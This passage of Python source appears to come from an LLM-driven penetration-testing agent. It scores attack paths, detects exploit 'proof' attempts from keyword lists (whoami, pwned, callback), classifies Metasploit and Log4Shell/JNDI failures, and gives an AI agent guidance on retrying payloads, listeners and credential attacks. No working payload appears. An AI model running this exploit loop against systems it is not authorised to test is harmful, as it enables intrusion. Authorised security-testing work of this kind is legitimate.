    if source in {"metasploit_payload_delivery", "metasploit_command_proof_pending"}:
        score += 35
    if source in {"metasploit_search_result", "metasploit_module_info", "exploitdb_result"}:
        score += 16
    if source == "hypothesis":
        score += 10
    if any(path.get("status") != "exhausted" for path in linked_paths):
        score += 10
    if linked_paths and all(path.get("status") == "exhausted" for path in linked_paths):
        score -= 30
    return score


def _surface_status_from_finding(finding_type: str, finding: dict[str, Any]) -> str:
    if finding_type in {"metasploit_search_result", "metasploit_module_info", "exploitdb_result"}:
        return "candidate"
    if finding_type in {"content_discovery", "web_scan_finding", "http_response", "web_fingerprint", "windows_enum"}:
        return "surface_seen"
    if finding_type == "nuclei_result":
        severity = str(finding.get("severity") or "").lower()
        has_cve = bool(str(finding.get("cve") or "").strip() or _find_cve_from_finding(finding))
        return "validated" if severity in {"medium", "high", "critical"} and has_cve else "surface_seen"
    if finding_type == "access_check":
        return "credential_valid" if finding.get("credential_valid") else "attempted"
    return "candidate"


def _service_from_url_or_port(finding: dict[str, Any]) -> str:
    for key in ("url", "matched_at"):
        value = str(finding.get(key) or "")
        hint = _url_service_hint(value)
        if hint:
            return hint
    port = finding.get("port")
    if port:
        return _normalize_service_hint(str(port))
    return ""


def _service_surface_title(service: Any) -> str:
    parts = [
        str(getattr(service, "service", "") or "").strip(),
        str(getattr(service, "product", "") or "").strip(),
        str(getattr(service, "version", "") or "").strip(),
    ]
    label = " ".join(part for part in parts if part).strip()
    return label or f"Open {getattr(service, 'port', '')}/{getattr(service, 'protocol', 'tcp')} service"


def _service_surface_label(service: Any) -> str:
    port = getattr(service, "port", "")
    protocol = str(getattr(service, "protocol", "") or "tcp").strip() or "tcp"
    name = _normalize_service_hint(str(getattr(service, "service", "") or port or ""))
    if port:
        return f"{protocol}:{port}/{name}"
    return name


def _service_surface_evidence(service: Any) -> str:
    parts = [
        str(getattr(service, "host", "") or ""),
        f"{getattr(service, 'port', '')}/{getattr(service, 'protocol', 'tcp')}",
        str(getattr(service, "service", "") or ""),
        str(getattr(service, "product", "") or ""),
        str(getattr(service, "version", "") or ""),
        str(getattr(service, "banner", "") or "")[:120],
    ]
    return " ".join(part for part in parts if part).strip()


def _service_surface_status(state: RunState, service: Any) -> str:
    service_name = _service_surface_label(service)
    linked = _linked_attack_paths_for_primary(
        state,
        {
            "target": str(getattr(service, "host", "") or ""),
            "service": service_name,
        },
        max_items=4,
    )
    if linked and all(path.get("status") == "exhausted" for path in linked):
        return "exhausted"
    if linked:
        return "path_active"
    return "surface_seen"


def _service_surface_priority(service: Any) -> int:
    score = 25
    if str(getattr(service, "product", "") or "").strip():
        score += 12
    if str(getattr(service, "version", "") or "").strip():
        score += 12
    if str(getattr(service, "banner", "") or "").strip():
        score += 6
    text = _service_surface_title(service).lower()
    if any(token in text for token in ("http", "web", "ssh", "smb", "winrm", "rdp", "rpc", "mq", "mqtt", "amqp")):
        score += 8
    return score


def _generic_control_priority_tools(state: RunState) -> list[str]:
    tools = [
        "kali_bash_exec",
        "local_file_write_artifact",
        "python_probe_runner",
        "kali_bash_status",
        "target_shell_command",
        "local_shell_command",
        "tool_search",
        "tool_detail",
        "local_file_read",
        "local_file_list",
        "metasploit_module_search",
        "metasploit_module_info",
        "metasploit_module_options",
        "metasploit_check",
        "metasploit_exploit",
        "metasploit_session_list",
        "metasploit_workspace_state",
        "credential_candidate_query",
    ]
    open_ports = {service.port for service in state.services if service.state == "open"}
    if open_ports.intersection({445, 5985, 5986, 3389}) and _focus_allows_windows_access_tools(state):
        tools.extend(["credential_candidate_query", "netexec_protocol_enum", "evil_winrm_connect_check", "xfreerdp_connect_check"])
    return list(dict.fromkeys(tools))


def _focus_allows_windows_access_tools(state: RunState) -> bool:
    focus = state.attack_surface_focus if isinstance(state.attack_surface_focus, dict) else {}
    if not focus:
        return True
    text = json.dumps(focus, ensure_ascii=False, sort_keys=True, default=str).lower()
    if any(token in text for token in ("cve-2021-44228", "log4j", "log4shell", "jndi", "8080")):
        return False
    if any(token in text for token in ("cve-2023-46604", "activemq", "openwire", "61616")):
        return False
    return any(token in text for token in ("winrm", "5985", "5986", "smb", "445", "rdp", "3389", "credential", "windows"))


def _is_runtime_work_order_deferred(observation: ToolObservation) -> bool:
    return any(
        str(finding.get("type") or "")
        in {
            "mandatory_work_order_required",
            "attack_surface_selection_deferred_for_discovery",
        }
        for finding in observation.parsed_findings
    )


def _find_cve_from_finding(finding: dict[str, Any]) -> str:
    text = json.dumps(finding, ensure_ascii=False, default=str)
    import re

    match = re.search(r"CVE-\d{4}-\d+", text, re.IGNORECASE)
    return match.group(0).upper() if match else ""


def _path_family(tool_id: str) -> str:
    return PATH_TOOL_FAMILIES.get(tool_id, "")


def _proof_loop_relevant_output(output: ToolOutput, observation: ToolObservation) -> bool:
    if _is_control_proof_attempt(output.tool_id, output.request_arguments):
        return True
    for finding in observation.parsed_findings:
        finding_type = str(finding.get("type") or "")
        if finding_type in {
            "proof_loop_observation",
            "target_command_result",
            "http_request_observed",
            "kali_bash_listener_state",
            "metasploit_command_proof_pending",
            "metasploit_payload_delivery",
        }:
            return True
    text = f"{observation.summary}\n{output.stdout}\n{output.stderr}".lower()
    return any(
        token in text
        for token in (
            "proof",
            "callback",
            "oob",
            "listener",
            "trigger sent",
            "exploit packet sent",
            "total requests received",
            "no callbacks received",
            "command primitive",
            "target state changed",
        )
    )


def _is_proof_observation_request(tool_id: str, arguments: dict[str, Any] | None) -> bool:
    if tool_id not in {"curl_http_probe", "local_shell_command", "kali_bash_exec", "kali_bash_status", "target_shell_command", "python_probe_runner"}:
        return False
    args = arguments or {}
    text = json.dumps(args, sort_keys=True, ensure_ascii=False, default=str).lower()
    proof_tokens = (
        "l4",
        "proof",
        "pwn",
        "pwned",
        "callback",
        "oob",
        "marker",
        "command evidence",
        "command proof",
        "evidence check",
        "control proof",
        "listener log",
        "log_tail",
    )
    if any(token in text for token in proof_tokens):
        return True
    url = str(args.get("url") or "")
    parsed = urlparse(url if "://" in url else f"http://{url}")
    path = (parsed.path or "").lower()
    return any(name in path for name in ("proof", "pwn", "marker", "callback", "whoami", "hostname"))


def _record_needs_control_proof(record: AttackPathRecord) -> bool:
    return any(reason in CONTROL_PROOF_FAILURE_REASONS for reason in record.failure_reasons)


def _is_control_proof_attempt(tool_id: str, arguments: dict[str, Any] | None) -> bool:
    args = arguments or {}
    if _is_proof_observation_request(tool_id, args):
        return True
    text = json.dumps(args, sort_keys=True, ensure_ascii=False, default=str).lower()
    proof_tokens = (
        "cmd/windows/generic",
        "cmd/unix/generic",
        "/generic",
        "\"cmd\"",
        "\"command\"",
        "whoami",
        "hostname",
        "ipconfig",
        "id ",
        "uname",
        "proof",
        "marker",
        "pwned",
        "callback",
        "oob",
        "listener",
        "log_tail",
        "session -l",
        "sessions -l",
        "workspace",
        "proof file",
        "target-readable",
    )
    if any(token in text for token in proof_tokens):
        return True
    if tool_id in {"metasploit_session_list", "metasploit_session_action", "metasploit_workspace_state", "kali_bash_status"}:
        return True
    if tool_id in {"metasploit_exploit", "metasploit_module_run"}:
        payload = str(args.get("payload") or args.get("PAYLOAD") or "").lower()
        options = args.get("extra_options") or args.get("options") or {}
        if "/generic" in payload:
            return True
        if isinstance(options, dict) and any(str(key).lower() in {"cmd", "command"} for key in options):
            return True
    return False


def _target_for_path(state: RunState, output: ToolOutput, observation: ToolObservation) -> str:
    for finding in observation.parsed_findings:
        for key in ("host", "target", "matched_at", "url"):
            value = finding.get(key)
            if value:
                host = _extract_host(str(value))
                if host:
                    return host
    return state.selected_target or state.intent.selected_target or state.intent.target or ""


def _service_for_path(output: ToolOutput, observation: ToolObservation) -> str:
    service_hint = _service_hint_from_arguments(output.tool_id, output.request_arguments)
    if service_hint:
        return service_hint
    for finding in observation.parsed_findings:
        service = str(finding.get("service") or finding.get("protocol") or finding.get("source") or "").strip()
        if service:
            return _normalize_service_hint(service)[:80]
        port = finding.get("port")
        if port:
            return _normalize_service_hint(str(port))
    if output.tool_id.startswith("metasploit"):
        text = f"{output.stdout}\n{output.stderr}".lower()
        if "smb" in text or "445" in text:
            return "smb"
        return _metasploit_module_service(output.request_arguments)
    if output.tool_id in {"evil_winrm_connect_check"}:
        return "winrm"
    if output.tool_id in {"xfreerdp_connect_check"}:
        return "rdp"
    if output.tool_id in {"smbclient_enum", "enum4linux_ng", "netexec_protocol_enum"}:
        return "smb"
    return output.tool_id


def _service_hint_from_arguments(tool_id: str, arguments: dict[str, Any] | None) -> str:
    args = arguments or {}
    for key in ("service", "protocol", "rport", "port"):
        value = str(args.get(key) or "").strip()
        if value:
            return _normalize_service_hint(value)
    url = str(args.get("url") or args.get("target") or args.get("rhosts") or "")
    url_hint = _url_service_hint(url)
    if url_hint:
        return url_hint
    if tool_id in {"evil_winrm_connect_check"}:
        return "winrm"
    if tool_id in {"xfreerdp_connect_check"}:
        return "rdp"
    if tool_id in {"smbclient_enum", "enum4linux_ng"}:
        return "smb"
    if tool_id == "netexec_protocol_enum":
        return _normalize_service_hint(str(args.get("protocol") or "smb"))
    if tool_id.startswith("metasploit"):
        module = str(args.get("module") or "").lower()
        if "smb" in module or "psexec" in module:
            return "smb"
        return _metasploit_module_service(args)
    return ""


def _path_id(family: str, target: str, service: str) -> str:
    base = f"{family}:{target or 'unknown'}:{service or 'unknown'}"
    digest = sha1(base.encode("utf-8")).hexdigest()[:10]
    return f"{family}:{digest}"


def _get_or_create_path(
    state: RunState,
    *,
    path_id: str,
    family: str,
    target: str,
    service: str,
) -> AttackPathRecord:
    for record in state.attack_paths:
        if record.id == path_id:
            return record
    record = AttackPathRecord(id=path_id, family=family, target=target, service=service)
    state.attack_paths.append(record)
    return record


def _attempt_signature(output: ToolOutput, observation: ToolObservation) -> str:
    normalized_command = _normalized_command(output.command)
    payload = {
        "tool_id": output.tool_id,
        "command": normalized_command,
        "status": output.status,
        "failure": observation.failure_category,
        "failure_reason": _failure_reason(output, observation),
        "findings": observation.parsed_findings[:6],
    }
    raw = json.dumps(payload, sort_keys=True, ensure_ascii=False, default=str)
    return sha1(raw.encode("utf-8")).hexdigest()[:16]


def _argument_fingerprint(tool_id: str, arguments: dict[str, Any] | None) -> str:
    if not arguments:
        return ""
    payload = {
        "tool_id": tool_id,
        "arguments": _normalize_arguments_for_fingerprint(arguments),
    }
    raw = json.dumps(payload, sort_keys=True, ensure_ascii=False, default=str)
    return sha1(raw.encode("utf-8")).hexdigest()[:16]


def _normalize_arguments_for_fingerprint(arguments: dict[str, Any]) -> dict[str, Any]:
    secret_like = {"password", "password_ref", "secret", "secret_ref", "token", "api_key"}
    normalized: dict[str, Any] = {}
    for key, value in sorted(arguments.items()):
        key_text = str(key)
        if key_text == "reason":
            continue
        if key_text.lower() in secret_like or key_text.lower().endswith(("_password", "_secret", "_token")):
            normalized[key_text] = "<redacted>"
        elif isinstance(value, dict):
            normalized[key_text] = _normalize_arguments_for_fingerprint(value)
        elif isinstance(value, (list, tuple, set)):
            normalized[key_text] = [str(item) for item in value]
        else:
            normalized[key_text] = str(value)
    return normalized


def _observation_progressed(output: ToolOutput, observation: ToolObservation) -> bool:
    if output.status in {"blocked", "invalid_arguments", "missing_binary", "timeout", "failed"}:
        return False
    for finding in observation.parsed_findings:
        finding_type = str(finding.get("type") or "")
        if finding_type == "credential_candidate_result" and int(finding.get("candidate_count") or 0) > 0:
            return True
        if finding_type == "metasploit_command_proof_pending":
            return True
        if finding_type == "metasploit_payload_delivery":
            return True
        if finding_type == "metasploit_session" and finding.get("status") == "opened":
            return True
        if finding_type == "target_command_result" and finding.get("control_evidence"):
            return True
        if finding_type == "target_command_result" and finding.get("impact_observed"):
            return True
        if finding_type == "access_check" and finding.get("control_evidence"):
            return True
        if finding_type == "proof_loop_observation":
            status = str(finding.get("status") or "")
            stage_flags = finding.get("stage_flags") if isinstance(finding.get("stage_flags"), dict) else {}
            if status in {"listener_ready", "trigger_sent", "jndi_lookup_seen", "payload_fetch_seen", "command_primitive_observed", "impact_observed"}:
                return True
            if any(bool(stage_flags.get(key)) for key in ("listener_ready", "trigger_sent", "jndi_lookup_seen", "payload_fetch_seen", "proof_callback_seen", "impact_observed")):
                return True
        if finding_type in {"service", "http_response", "web_fingerprint", "httpx_probe", "content_discovery"}:
            return True
        if finding_type in {"metasploit_check_result", "nuclei_result"} and str(finding.get("status") or "") in {
            "vulnerable",
            "confirmed",
        }:
            return True
    text = f"{observation.summary}\n{output.stdout}\n{output.stderr}".lower()
    if "no session was created" in text or "exploit completed, but no session" in text:
        return False
    if "authentication failed" in text or "logon failure" in text or "access denied" in text:
        return False
    return bool(observation.parsed_findings and output.status == "success")


def _failure_reason(output: ToolOutput, observation: ToolObservation) -> str:
    for finding in observation.parsed_findings:
        if finding.get("type") == "tool_exec_failure_feedback":
            failure_class = str(finding.get("failure_class") or "").strip()
            if failure_class:
                return failure_class
        if finding.get("type") == "attack_path_retry_deferred":
            return "retry_deferred_repeated_path"
        if finding.get("type") == "proof_loop_observation":
            reasons = finding.get("failure_reasons")
            if isinstance(reasons, list) and reasons:
                return str(reasons[0])
            status = str(finding.get("status") or "").strip()
            if status in {"listener_ready", "trigger_sent", "jndi_lookup_seen", "payload_fetch_seen"}:
                return f"proof_loop_{status}"
        if finding.get("type") == "metasploit_command_proof_pending":
            return "proof_pending"
        if finding.get("type") == "metasploit_payload_delivery":
            return "payload_delivered_no_session" if str(finding.get("followup") or "") == "payload_delivered_no_session" else "payload_delivery_seen"
    text = f"{observation.summary}\n{output.stdout}\n{output.stderr}".lower()
    if any(token in text for token in ("no ldap request", "no ldap requests", "no jndi callback", "no jndi lookup", "ldap listener received 0")):
        return "input_sink_not_found"
    if "jndi_lookup_without_payload_fetch" in text or "lookup listener was reached" in text:
        return "jndi_lookup_without_payload_fetch"
    if any(token in text for token in ("total requests received: 0", "no callbacks received", "no callback received", "no requests received")):
        return "no_payload_fetch_or_callback"
    if "can't open file" in text or "no such file or directory" in text:
        return "local_artifact_path_error"
    if "traceback (most recent call last)" in text or "syntaxerror" in text:
        return "helper_script_error"
    if "no session was created" in text or "exploit completed, but no session" in text:
        return "no_session"
    if "rex::bindfailed" in text or "address is already in use" in text or "address already in use" in text:
        return "listener_port_conflict"
    if "payload is not valid" in text or "value specified for payload is not valid" in text:
        return "invalid_payload_option"
    if "the connection timed out" in text or "reverse connect failed" in text or "handler failed" in text:
        return "callback_or_listener_failed"
    if observation.failure_category:
        return observation.failure_category
    if "metasploit local handler/server stopped" in text:
        return "local_handler_stopped_no_target_impact"
    if "authentication failed" in text or "logon failure" in text:
        return "credential_invalid"
    if "access denied" in text:
        return "access_denied"
    if "anonymous" in text and ("denied" in text or "failed" in text):
        return "anonymous_access_failed"
    if "environment secret is not set" in text:
        return "configured_secret_missing"
    if "credential candidate" in text and "candidate_count" in text:
        return "credential_candidates_listed"
    if output.status == "success":
        return "no_new_control_evidence"
    return output.status or "unknown"


def _local_repair_failure_reason(output: ToolOutput, observation: ToolObservation) -> str:
    for finding in observation.parsed_findings:
        if finding.get("type") == "tool_exec_failure_feedback":
            failure_class = str(finding.get("failure_class") or "").strip()
            if failure_class in LOCAL_REPAIR_FAILURE_REASONS:
                return failure_class
        if finding.get("type") == "tool_dependency_missing":
            return "dependency_missing"
    if output.status not in {"failed", "invalid_arguments", "missing_binary", "timeout"}:
        return ""
    reason = _failure_reason(output, observation)
    return reason if reason in LOCAL_REPAIR_FAILURE_REASONS else ""


def _annotate_latest_repairable_path(
    state: RunState,
    output: ToolOutput,
    observation: ToolObservation,
    repair_reason: str,
) -> None:
    candidates = [
        record
        for record in state.attack_paths
        if record.status != "exhausted" or any(reason in LOCAL_REPAIR_FAILURE_REASONS for reason in record.failure_reasons)
    ]
    if not candidates:
        family = _path_family(output.tool_id)
        if not family:
            return
        target = _target_for_path(state, output, observation)
        service = _service_for_path(output, observation)
        candidates = [
            _get_or_create_path(
                state,
                path_id=_path_id(family, target, service),
                family=family,
                target=target,
                service=service,
            )
        ]
    record = sorted(candidates, key=lambda item: item.last_updated_step, reverse=True)[0]
    record.last_tool_id = output.tool_id
    record.last_status = output.status
    record.last_failure_category = observation.failure_category or ""
    record.last_reason = repair_reason
    record.last_updated_step = state.step_index
    if record.retry_budget <= 0:
        record.retry_budget = _path_retry_budget(record.family)
    if record.remaining_retry_budget <= 0:
        record.remaining_retry_budget = record.retry_budget
    if repair_reason and repair_reason not in record.failure_reasons:
        record.failure_reasons.append(repair_reason)
    evidence = _evidence_line(output, observation)
    if evidence and evidence not in record.evidence:
        record.evidence.append(evidence)
    record.status = "active"
    record.next_guidance = _path_guidance(record)
    record.candidate_next_paths = _candidate_next_paths(record, state)
    record.missing_external_facts = _missing_external_facts(record)
    record.blocked_tool_ids = _blocked_tools_for_record(record)


def _evidence_line(output: ToolOutput, observation: ToolObservation) -> str:
    if observation.parsed_findings:
        return json.dumps(observation.parsed_findings[:3], ensure_ascii=False, default=str)[:500]
    return (observation.summary or output.stdout or output.stderr)[:500]


def _path_guidance(record: AttackPathRecord) -> list[str]:
    if record.status != "exhausted":
        repairable = any(reason in LOCAL_REPAIR_FAILURE_REASONS for reason in record.failure_reasons)
        if record.no_progress_attempts or repairable:
            guidance = [
                "Avoid repeating the same tool arguments.",
                "Try a different adapter, payload family, service path, or validation method.",
                "For exploit-framework paths, check session/workspace state, then prefer Kali-initiated remote command output or a target-readable proof file before another similar session payload; use callback/log proof only for blind RCE.",
                f"Remaining retry budget for this path: {record.remaining_retry_budget}.",
            ]
            if repairable and not record.no_progress_attempts:
                guidance[0] = "Repair the local tool/listener/payload configuration and retry this same focus; this did not consume target attack-path budget."
            if "proof_pending" in record.failure_reasons:
                guidance.insert(1, "A generic command payload was delivered; verify its proof file, callback, or command-output artifact before treating the path as failed.")
            if "payload_delivered_no_session" in record.failure_reasons or "payload_delivery_seen" in record.failure_reasons:
                guidance.insert(1, "Payload/config delivery was observed; pivot to a small command proof, target-readable proof file, or session follow-up instead of repeating a similar session payload.")
            if "listener_port_conflict" in record.failure_reasons:
                guidance.insert(1, "A listener/handler port conflict was observed; inspect/kill stale jobs or choose a fresh LHOST/LPORT/SRVPORT before retrying.")
            if "listener_port_busy" in record.failure_reasons:
                guidance.insert(1, "The proof listener port is busy; inspect/kill stale jobs or choose a fresh port before triggering the proof again.")
            if "local_artifact_path_error" in record.failure_reasons:
                guidance.insert(1, "The helper failed locally because an artifact path/cwd was wrong; fix the path and rerun the same proof helper before changing target paths.")
            if "helper_script_error" in record.failure_reasons:
                guidance.insert(1, "The helper script failed locally; inspect the traceback/syntax error, patch the artifact, and rerun it before treating the exploit as failed.")
            if "input_sink_not_found" in record.failure_reasons:
                guidance.insert(1, "The trigger did not reach the lookup/listener sink; keep listeners running and enumerate real logged inputs such as path, query, headers, service-specific headers, body/form/json fields, and log-visible fields.")
            if "jndi_lookup_without_payload_fetch" in record.failure_reasons:
                guidance.insert(1, "The JNDI/lookup listener was reached but payload/class fetch or command proof did not follow; verify helper codebase URL, class server, class name/path, Java trust settings, and helper output before changing attack surfaces.")
            if "no_payload_fetch_or_callback" in record.failure_reasons:
                guidance.insert(1, "Listener/trigger proof produced no target fetch or callback; debug listener reachability, trigger packet/request construction, and payload URL with reliable source before broad pivoting.")
            if "payload_fetch_without_command_callback" in record.failure_reasons:
                guidance.insert(1, "Target fetched the payload but no command proof callback/readback appeared; simplify command payload and fix quoting/environment before retrying.")
            if "target_readback_missing" in record.failure_reasons:
                guidance.insert(1, "The helper sent a trigger but did not observe proof; read the target marker/callback log or fix the trigger/payload construction before changing paths.")
            if any(reason.startswith("proof_loop_") for reason in record.failure_reasons):
                guidance.insert(1, "A generic proof-loop stage is in progress; continue from the recorded stage instead of restarting unrelated enumeration.")
            if "invalid_payload_option" in record.failure_reasons:
                guidance.insert(1, "The selected payload/module option was invalid; query module options or choose a compatible payload before retrying.")
            return guidance
        return ["Continue only if the next tool can add new evidence."]
    guidance = [
        "This path has repeated no-progress evidence; switch to another attack path unless a materially new parameter is available.",
    ]
    if record.family == "exploit_framework":
        if _record_needs_control_proof(record):
            guidance[0] = (
                "This exploit path has no session yet, but proof-oriented attempts are still allowed when they materially change "
                "payload/CMD/listener/proof-file/session-follow-up; switch only after those control-proof options are tried. "
                "Do not repeat the same reverse session payload."
            )
        guidance.extend(
            [
                "Check session list/workspace before retrying exploit.",
                "If payload/config delivery was observed, treat the exploit primitive as proof-pending and verify command execution with a small command, proof file, or target-source callback.",
                "Prefer Kali-initiated remote command output or a target-readable proof file before another similar session payload; use callback/log proof only for blind RCE.",
                "If a handler/listener bind failed, clear stale jobs/listeners or use a fresh port before declaring the exploit path failed.",
                "If a helper/listener/trigger proof failed locally, patch the helper or listener first; do not count local helper failure as target exploit failure.",
                "If no payload fetch/callback appeared, debug the trigger and payload URL construction using reliable source or a known-good implementation before broad pivoting.",
                "If payload fetch appeared but command proof did not, reduce the command to a minimal marker/callback/readback and fix quoting/environment.",
                "If the payload was invalid, query module options and retry only with a compatible payload/CMD combination.",
                "Retry exploit only with a materially new payload, target option, callback/listener setting, or module.",
                "Try credential, web console, or alternate service paths instead of repeating payloads.",
            ]
        )
    if record.family in {"credential_access", "windows_access"}:
        guidance.extend(
            [
                "Try anonymous/default/configured credentials only within policy budget.",
                "If no credential source exists, record credential gap and switch paths.",
            ]
        )
    if record.family == "web_surface":
        guidance.append("Switch wordlist/tool/profile or move to hypothesis if web discovery adds no new surface.")
    return guidance


def _blocked_tools_for_record(record: AttackPathRecord) -> list[str]:
    if record.status != "exhausted":
        return []
    blocked = []
    if record.last_tool_id:
        blocked.append(record.last_tool_id)
    if record.repeated_tool_count >= _repeated_tool_attempts_limit(record.family):
        blocked.extend(tool for tool in record.tried_tools if tool == record.last_tool_id)
    return sorted(set(blocked))


def _candidate_next_paths(record: AttackPathRecord, state: RunState) -> list[str]:
    open_ports = {service.port for service in state.services if service.state == "open"}
    candidates: list[str] = []
    has_web = any(_is_web_service(service) for service in state.services if service.state == "open")
    has_non_web_tcp = any(
        service.state == "open"
        and not _is_web_service(service)
        and service.port not in {445, 3389, 5985, 5986}
        for service in state.services
    )
    if record.family == "exploit_framework":
        candidates.append("llm_built_poc_artifact")
        candidates.append("listener_trigger_observer_loop")
        candidates.append("target_command_proof")
        candidates.append("target_readable_proof_file_check")
        candidates.append("oob_command_proof")
        candidates.append("metasploit_cmd_generic_proof")
        candidates.append("metasploit_session_workspace_followup")
        if has_web:
            candidates.append("web_surface_followup")
        if 445 in open_ports:
            candidates.append("smb_windows_access")
        if 5985 in open_ports:
            candidates.append("winrm_access")
        if 3389 in open_ports:
            candidates.append("rdp_access")
        if has_non_web_tcp:
            candidates.append("non_web_service_followup")
    elif record.family == "proof_loop":
        candidates.extend(
            [
                "fix_helper_artifact_or_cwd",
                "restart_or_change_listener_port",
                "debug_trigger_and_payload_url",
                "enumerate_real_input_sinks",
                "verify_jndi_helper_and_class_server",
                "simplify_command_marker",
                "rerun_same_proof_loop_with_material_fix",
                "read_listener_or_target_proof_artifact",
            ]
        )
    elif record.family in {"credential_access", "windows_access"}:
        if has_web:
            candidates.append("web_auth_candidate_check")
        candidates.append("exploit_framework_or_service_specific_validation")
    elif record.family == "web_surface":
        if has_non_web_tcp:
            candidates.append("non_web_service_validation")
        if 445 in open_ports:
            candidates.append("windows_smb_enumeration")
    return candidates[:6]


def _path_retry_budget(family: str) -> int:
    if family == "exploit_framework":
        return EXPLOIT_FRAMEWORK_MAX_PATH_ATTEMPTS
    if family == "proof_loop":
        return EXPLOIT_FRAMEWORK_MAX_PATH_ATTEMPTS
    return MAX_PATH_ATTEMPTS


def _path_failure_budget(family: str) -> int:
    if family == "exploit_framework":
        return EXPLOIT_FRAMEWORK_MAX_PATH_FAILURES
    if family == "proof_loop":
        return EXPLOIT_FRAMEWORK_MAX_PATH_FAILURES
    return MAX_PATH_FAILURES


def _repeated_tool_attempts_limit(family: str) -> int:
    if family == "exploit_framework":
        return EXPLOIT_FRAMEWORK_MAX_REPEATED_TOOL_ATTEMPTS
    if family == "proof_loop":
        return EXPLOIT_FRAMEWORK_MAX_REPEATED_TOOL_ATTEMPTS
    return MAX_REPEATED_TOOL_ATTEMPTS


def _active_alternative_paths(record: AttackPathRecord, state: RunState) -> list[dict[str, Any]]:
    alternatives: list[dict[str, Any]] = []
    for candidate in sorted(state.attack_paths, key=lambda item: item.last_updated_step, reverse=True):
        if candidate.id == record.id or candidate.status == "exhausted":
            continue
        alternatives.append(
            {
                "id": candidate.id,
                "family": candidate.family,
                "service": candidate.service,
                "status": candidate.status,
                "attempts": candidate.attempts,
                "last_tool_id": candidate.last_tool_id,
                "next_guidance": candidate.next_guidance[:2],
            }
        )
        if len(alternatives) >= 5:
            break
    if alternatives:
        return alternatives

    # If no path record exists yet for some open service, expose service-level
    # alternatives without hard-coding any product family. The LLM decides which
    # path to try next from observed service evidence.
    tried_services = {path.service for path in state.attack_paths if path.service}
    for service in state.services:
        if service.state != "open":
            continue
        service_name = _normalize_service_hint(service.service or str(service.port))
        if service_name and service_name in tried_services:
            continue
        alternatives.append(
            {
                "id": f"untried:{service.host}:{service.port}",
                "family": "untried_service",
                "service": service_name or str(service.port),
                "status": "candidate",
                "attempts": 0,
                "last_tool_id": "",
                "next_guidance": ["Use tool_search/tool_detail and kali_bash_exec or registered adapters to validate this observed service path."],
            }
        )
        if len(alternatives) >= 5:
            break
    return alternatives


def _switch_condition(record: AttackPathRecord) -> str:
    if record.status == "exhausted":
        return (
            "Switch now unless the next attempt changes service, module, payload, listener, credential candidate, "
            "or other material option."
        )
    if record.no_progress_attempts:
        return "One no-progress attempt recorded; retry only with changed arguments or a different adapter."
    return "Continue only if the next action can add new evidence."


def _missing_external_facts(record: AttackPathRecord) -> list[str]:
    facts: list[str] = []
    if "configured_secret_missing" in record.failure_reasons:
        facts.append("configured credential environment variable")
    if record.family in {"credential_access", "windows_access"} and record.status == "exhausted":
        if any(reason in record.failure_reasons for reason in ("credential_invalid", "access_denied", "anonymous_access_failed")):
            facts.append("valid credential not found within bounded candidate budget")
    if record.family == "exploit_framework":
        if "callback_or_listener_failed" in record.failure_reasons:
            facts.append("working session, Kali-initiated remote command proof, or target-readable proof file")
        if "no_session" in record.failure_reasons:
            facts.append("session/remote command output or target-readable proof file; callback only if the exploit is blind")
        if "payload_delivered_no_session" in record.failure_reasons or "payload_delivery_seen" in record.failure_reasons:
            facts.append("proof of command execution after observed payload/config delivery")
    return facts


def _exploit_recovery_hint(state: RunState) -> str:
    exploit_paths = [
        path
        for path in state.attack_paths
        if path.family == "exploit_framework"
        and any(reason in path.failure_reasons for reason in ("no_session", "callback_or_listener_failed", "payload_delivered_no_session", "payload_delivery_seen"))
        and path.last_updated_step >= 0
    ]
    if not exploit_paths:
        return ""
    latest = sorted(exploit_paths, key=lambda item: item.last_updated_step, reverse=True)[0]
    if "callback_or_listener_failed" in latest.failure_reasons:
        return "Latest exploit path hit a callback/listener failure; inspect session/workspace state, then pivot to Kali-initiated remote command output or a target-readable proof file before another similar session payload."
    if "payload_delivered_no_session" in latest.failure_reasons or "payload_delivery_seen" in latest.failure_reasons:
        return "Latest exploit path delivered a remote payload/config but no session; keep the same proven primitive and verify a small command proof, target-readable proof file, or target-source callback before switching away."
    if "no_session" in latest.failure_reasons:
        return "Latest exploit path completed without a session; check for an existing session, then pivot to remote command output or a target-readable proof file, using OOB callback/HTTP request only for blind RCE."
    return ""


def _extract_host_from_arguments(arguments: dict[str, Any]) -> str:
    for key in ("target", "rhosts", "host", "ip", "url", "url_template"):
        value = arguments.get(key)
        if value in (None, ""):
            continue
        if isinstance(value, list):
            value = value[0] if value else ""
        host = _extract_host(str(value))
        if host and "FUZZ" not in host:
            return host
    return ""


def _normalize_service_hint(value: str) -> str:
    text = str(value or "").strip().lower()
    aliases = {
        "445": "smb",
        "microsoft-ds": "smb",
        "3389": "rdp",
        "5985": "winrm",
        "5986": "winrm",
        "http": "http",
        "https": "https",
    }
    if text in aliases:
        return aliases[text]
    if text.isdigit():
        return f"tcp:{text}"
    return text


def _url_service_hint(value: str) -> str:
    if not value:
        return ""
    parsed = urlparse(value if "://" in value else f"//{value}")
    scheme = parsed.scheme.lower()
    if scheme in {"http", "https"}:
        return scheme
    port = parsed.port
    if port:
        return _normalize_service_hint(str(port))
    return ""


def _metasploit_module_service(arguments: dict[str, Any] | None) -> str:
    args = arguments or {}
    module = str(args.get("module") or "").strip().lower()
    if not module:
        return ""
    leaf = module.rsplit("/", 1)[-1]
    if not leaf:
        return "metasploit_module"
    return f"metasploit:{leaf[:60]}"


def _is_web_service(service: Any) -> bool:
    text = " ".join(
        str(getattr(service, key, "") or "")
        for key in ("service", "product", "banner")
    ).lower()
    return any(token in text for token in ("http", "https", "www", "web"))


def _normalized_command(command: tuple[str, ...] | list[str]) -> list[str]:
    normalized: list[str] = []
    redact_next = False
    for part in command:
        text = str(part)
        if redact_next:
            normalized.append("<redacted>")
            redact_next = False
            continue
        lowered = text.lower()
        if lowered in {"-p", "/p", "--password", "--pass"}:
            normalized.append(text)
            redact_next = True
            continue
        if lowered.startswith("/p:"):
            normalized.append("/p:<redacted>")
            continue
        if "%" in text:
            user = text.split("%", 1)[0]
            normalized.append(f"{user}%<redacted>")
            continue
        normalized.append(text)
    return normalized


def _extract_host(value: str) -> str:
    from urllib.parse import urlparse

    if "://" in value:
        return urlparse(value).hostname or ""
    return value.split("/")[0].split(":")[0].strip("[]")
